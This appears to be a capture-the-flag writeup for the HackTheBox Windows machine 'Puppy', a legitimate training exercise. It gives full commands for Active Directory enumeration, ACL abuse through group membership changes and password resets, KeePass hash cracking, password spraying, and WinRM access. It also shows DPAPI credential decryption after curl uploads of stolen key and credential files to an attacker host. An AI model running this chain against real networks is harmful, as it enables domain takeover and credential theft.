---
description: >-
  HackTheBox Medium Windows machine writeup covering Active Directory
  enumeration, ACL abuse, KeePass credential recovery, WinRM access, and DPAPI
  credential discovery.
icon: microsoft
---

# Puppy HackTheBox Writeup: Active Directory ACL Abuse and DPAPI

{% embed url="https://app.hackthebox.com/machines/puppy" %}

Puppy starts with valid credentials: `levi.james / KingofAkron2025!`.

{% hint style="warning" %}
**Skills:**

* Active Directory enumeration and ACL abuse
* KeePass credential recovery and password spraying
* WinRM access and DPAPI credential recovery
{% endhint %}

## Puppy HackTheBox Writeup: Active Directory ACL Abuse and DPAPI

### Reconnaissance

Create a workspace and confirm that the target is reachable.

```bash
mkdir {nmap,content,script,exploit}

ping -c 1 10.129.232.75
```

<figure><img src="../../.gitbook/assets/image (2951).png" alt="Target connectivity"><figcaption><p>Target connectivity is confirmed.</p></figcaption></figure>

Run a full TCP scan.

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.129.232.75 -oG allPorts
```

> 53,88,111,135,139,389,445,464,593,636,2049,3260,3268,3269,5985,9389,49664,49667,49669,49676,49691,51877,52850

<figure><img src="../../.gitbook/assets/image (2965).png" alt="Full TCP port scan"><figcaption><p>Initial port discovery.</p></figcaption></figure>

Run service and version detection against the discovered ports.

```bash
nmap -sCV -p53,88,111,135,139,389,445,464,593,636,2049,3260,3268,3269,5985,9389,49664,49667,49669,49676,49691,51877,52850 10.129.232.75 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (2966).png" alt="Service enumeration"><figcaption><p>Service detection confirms an Active Directory target.</p></figcaption></figure>

Add the domain names to `/etc/hosts`.

```bash
echo '10.129.232.75 dc.puppy.htb puppy.htb' >> /etc/hosts
```

<figure><img src="../../.gitbook/assets/image (2968).png" alt="Hosts file entry"><figcaption><p>The Puppy domain resolves locally.</p></figcaption></figure>

### Domain enumeration

Enumerate domain users with the supplied credentials.

{% code overflow="wrap" %}
```bash
rpcclient -U 'levi.james%KingofAkron2025!' 10.129.232.75 -c 'enumdomusers' | awk -F'[][]' '/user:/ {print $2}' > users.txt
```
{% endcode %}

> Administrator\
> Guest\
> krbtgt\
> levi.james\
> ant.edwards\
> adam.silver\
> jamie.williams\
> steph.cooper\
> steph.cooper\_adm

<figure><img src="../../.gitbook/assets/image (2969).png" alt="Domain user enumeration"><figcaption><p>RPC returns the domain user list.</p></figcaption></figure>

Collect Active Directory objects and ACLs with BloodHound.

{% code overflow="wrap" %}
```bash
bloodhound-python -u 'levi.james' -p 'KingofAkron2025!' -d puppy.htb -dc dc.puppy.htb -ns 10.129.232.75 -c All --zip
```
{% endcode %}

BloodHound shows that `levi.james` belongs to **HR**. This group has `GenericWrite` over **DEVELOPERS**.

<figure><img src="../../.gitbook/assets/image (2970).png" alt="HR GenericWrite over Developers"><figcaption><p>The HR group can modify Developers membership.</p></figcaption></figure>

### ACL abuse: Levi to Developers

Add `levi.james` to the **DEVELOPERS** group.

{% code overflow="wrap" %}
```bash
net rpc group addmem "DEVELOPERS" "LEVI.JAMES" -U "puppy.htb"/"levi.james"%'KingofAkron2025!' -S "10.129.232.75"
```
{% endcode %}

Verify the new group membership.

{% code overflow="wrap" %}
```bash
net rpc group members 'DEVELOPERS' -U "puppy.htb"/"levi.james"%'KingofAkron2025!' -S "10.129.232.75"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2971).png" alt="Developers group membership"><figcaption><p>Levi is now a member of Developers.</p></figcaption></figure>

The group membership grants access to the `DEV` SMB share.

{% code overflow="wrap" %}
```bash
smbmap -H 10.129.232.75 -u 'levi.james' -p 'KingofAkron2025!'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2976).png" alt="SMB share permissions"><figcaption><p>The DEV share is readable.</p></figcaption></figure>

Connect to the share.

{% code overflow="wrap" %}
```bash
smbclient --user "levi.james" --password 'KingofAkron2025!' "//10.129.232.75/DEV"
```
{% endcode %}

The share contains a project directory, a KeePass database, and a KeePassXC installer. Download its contents.

{% code overflow="wrap" %}
```bash
prompt OFF
recurse ON
mget *
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2977).png" alt="DEV share download"><figcaption><p>The DEV share contents are downloaded.</p></figcaption></figure>

### KeePass credential recovery

Extract a crackable hash from `recovery.kdbx`.

{% code overflow="wrap" %}
```
keepass2john recovery.kdbx
```
{% endcode %}

The command produces this hash:

{% code overflow="wrap" %}
```bash
recovery:$keepass$*4*37*ef636ddf*67108864*19*4*bf70d9925723ccf623575d62e4c4fb590a2b2b4323ac35892cf2662853527714*d421b15d6c79e29ecb70c8e1c2e92b4b27dc8d9ae6d8107292057feb92441470*03d9a29a67fb4bb500000400021000000031c1f2e6bf714350be5805216afc5aff0304000000010000000420000000bf70d9925723ccf623575d62e4c4fb590a2b2b4323ac35892cf266285352771407100000000ab56ae17c5cebf440092907dac20a350b8b00000000014205000000245555494410000000ef636ddf8c29444b91f7a9a403e30a0c05010000004908000000250000000000000005010000004d080000000000000400000000040100000050040000000400000042010000005320000000d421b15d6c79e29ecb70c8e1c2e92b4b27dc8d9ae6d8107292057feb9244147004010000005604000000130000000000040000000d0a0d0a*31614848015626f2451cc4d07ce9a281a416c8e8c2ff8cc45c69ce1f4daef0e9
```
{% endcode %}

Crack the hash with John the Ripper.

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash
```
{% endcode %}

The KeePass password is `liverpool`.

<figure><img src="../../.gitbook/assets/image (2978).png" alt="KeePass password recovered"><figcaption><p>The KeePass database password is recovered.</p></figcaption></figure>

The database contains several candidate passwords:

> HJKL2025!\
> Antman2025!\
> JamieLove2025!\
> ILY2025!\
> Steve2025!

<figure><img src="../../.gitbook/assets/image (2979).png" alt="KeePass credentials"><figcaption><p>The KeePass database provides several credentials.</p></figcaption></figure>

Test the recovered passwords against the enumerated users.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.232.75 -u users.txt -p passwords --continue-on-success
```
{% endcode %}

`ant.edwards` authenticates with `Antman2025!`.

<figure><img src="../../.gitbook/assets/image (2980).png" alt="Ant Edwards credentials validated"><figcaption><p>Ant Edwards authenticates successfully.</p></figcaption></figure>

### ACL abuse: Ant to Adam

BloodHound shows that `ant.edwards` belongs to **Senior Devs**. The group has control over `adam.silver`.

<figure><img src="../../.gitbook/assets/image (2981).png" alt="Senior Devs control over Adam Silver"><figcaption><p>Ant Edwards can reset Adam Silver's password.</p></figcaption></figure>

Reset Adam's password.

{% code overflow="wrap" %}
```bash
net rpc password "Adam.silver" "newP@ssword2022" -U "puppy.htb"/"ant.edwards"%'Antman2025!' -S "10.129.232.75"
```
{% endcode %}

Validate the new credentials. The account is disabled.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.232.75 -u 'Adam.silver' -p 'newP@ssword2022'   
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2982).png" alt="Disabled Adam Silver account"><figcaption><p>The password reset succeeds, but Adam's account is disabled.</p></figcaption></figure>

Use `ldap_shell.py` as Ant.

{% code overflow="wrap" %}
```bash
ldap_shell.py -dc-ip 10.129.232.75 'puppy.htb/ant.edwards:Antman2025!'@dc.puppy.htb -debug
```
{% endcode %}

Enable Adam's account.

{% code overflow="wrap" %}
```bash
enable_account adam.silver
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2983).png" alt="Adam Silver account enabled"><figcaption><p>Adam Silver's account is enabled.</p></figcaption></figure>

### User access: Adam Silver

Connect over WinRM and retrieve the user flag.

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.232.75 -u 'Adam.silver' -p 'newP@ssword2022'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2984).png" alt="Adam Silver WinRM access"><figcaption><p>WinRM access as Adam provides the user flag.</p></figcaption></figure>

### Backup credential recovery

The root directory contains a backup archive. Download it.

{% code overflow="wrap" %}
```bash
download "C:/Backups/site-backup-2024-12-30.zip"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2985).png" alt=""><figcaption></figcaption></figure>

The archive contains `nms-auth-config.xml.bak`, which exposes this password:

{% code overflow="wrap" %}
```bash
ChefSteph2025!
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2986).png" alt=""><figcaption></figcaption></figure>

The password belongs to `steph.cooper`. Confirm it against the domain users.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.232.75 -u steph.cooper -p 'ChefSteph2025!' --continue-on-success
```
{% endcode %}

### DPAPI credential recovery

Run WinPEAS. Its output indicates that credentials may be available in Windows Credential Manager.

<figure><img src="../../.gitbook/assets/image (2987).png" alt=""><figcaption></figcaption></figure>

#### Enumerate Credential Manager files

List the Credential Manager files for Steph Cooper.

{% code overflow="wrap" %}
```bash
ls -r -force -ea silentlycontinue ~\AppData\Local\Microsoft\Credentials\ | select -expand fullname
ls -r -force -ea silentlycontinue ~\AppData\Roaming\Microsoft\Credentials\ | select -expand fullname
```
{% endcode %}

The following credential files are present:

{% code overflow="wrap" %}
```bash
C:\Users\steph.cooper\AppData\Local\Microsoft\Credentials\DFBE70A7E5CC19A398EBF1B96859CE5D
C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials\C8D69EBE9A43E9DEBF6B5FBD48B521B9
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2990).png" alt=""><figcaption></figcaption></figure>

Enumerate the stored DPAPI master keys.

{% code overflow="wrap" %}
```bash
ls -r -force ~\AppData\Roaming\Microsoft\Protect\ | ? { $_.Name -notin $('CREDHIST', 'Preferred', 'SYNCHIST') } | select -expand fullname
```
{% endcode %}

{% code overflow="wrap" %}
```bash
C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-2281216199-1107
C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-2281216199-1107\556a2412-1275-4ccf-b721-e6a0b4f90407
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2991).png" alt=""><figcaption></figcaption></figure>

Decrypt the master key with the user's SID and password. Retrieve the SID with `whoami /all`:

`S-1-5-21-1487982659-1829050783-2281216199-1107`

<figure><img src="../../.gitbook/assets/image (2992).png" alt=""><figcaption></figcaption></figure>

Transfer the DPAPI master-key file to the attack host.

{% code overflow="wrap" %}
```bash
python3 -m uploadserver 8000
```
{% endcode %}

{% code overflow="wrap" %}
```bash
curl.exe -F 'files=@C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-2281216199-1107\556a2412-1275-4ccf-b721-e6a0b4f90407' http://10.10.15.2:8000/upload
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2993).png" alt=""><figcaption></figcaption></figure>

Decrypt the master-key file.

{% code overflow="wrap" %}
```bash
dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 -sid S-1-5-21-1487982659-1829050783-2281216199-1107 -password 'ChefSteph2025!'
```
{% endcode %}

* 0xd9a570722fbaf7149f9f9d691b0e137b7413c1414c452f9c77d6d8a8ed9efe3ecae990e047debe4ab8cc879e8ba99b31cdb7abad28408d8d9cbfdcaf319e9c84

<figure><img src="../../.gitbook/assets/image (2994).png" alt=""><figcaption></figcaption></figure>

The master key is now decrypted. Use it to read the credential blob.

Transfer the Credential Manager file to the attack host.

{% code overflow="wrap" %}
```bash
curl.exe -F 'files=@C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials\C8D69EBE9A43E9DEBF6B5FBD48B521B9' http://10.10.15.2:8000/upload
```
{% endcode %}

Decrypt the credential blob with the recovered master key.

{% code overflow="wrap" %}
```bash
dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key '0xd9a570722fbaf7149f9f9d691b0e137b7413c1414c452f9c77d6d8a8ed9efe3ecae990e047debe4ab8cc879e8ba99b31cdb7abad28408d8d9cbfdcaf319e9c84'
```
{% endcode %}

The decrypted blob contains the password for `steph.cooper_adm`.

`FivethChipOnItsWay2025!`

<figure><img src="../../.gitbook/assets/image (2995).png" alt=""><figcaption></figcaption></figure>

### Administrator access

Connect over WinRM as `steph.cooper_adm` and retrieve the root flag.

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.232.75 -u 'steph.cooper_adm' -p 'FivethChipOnItsWay2025!'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2996).png" alt=""><figcaption></figcaption></figure>
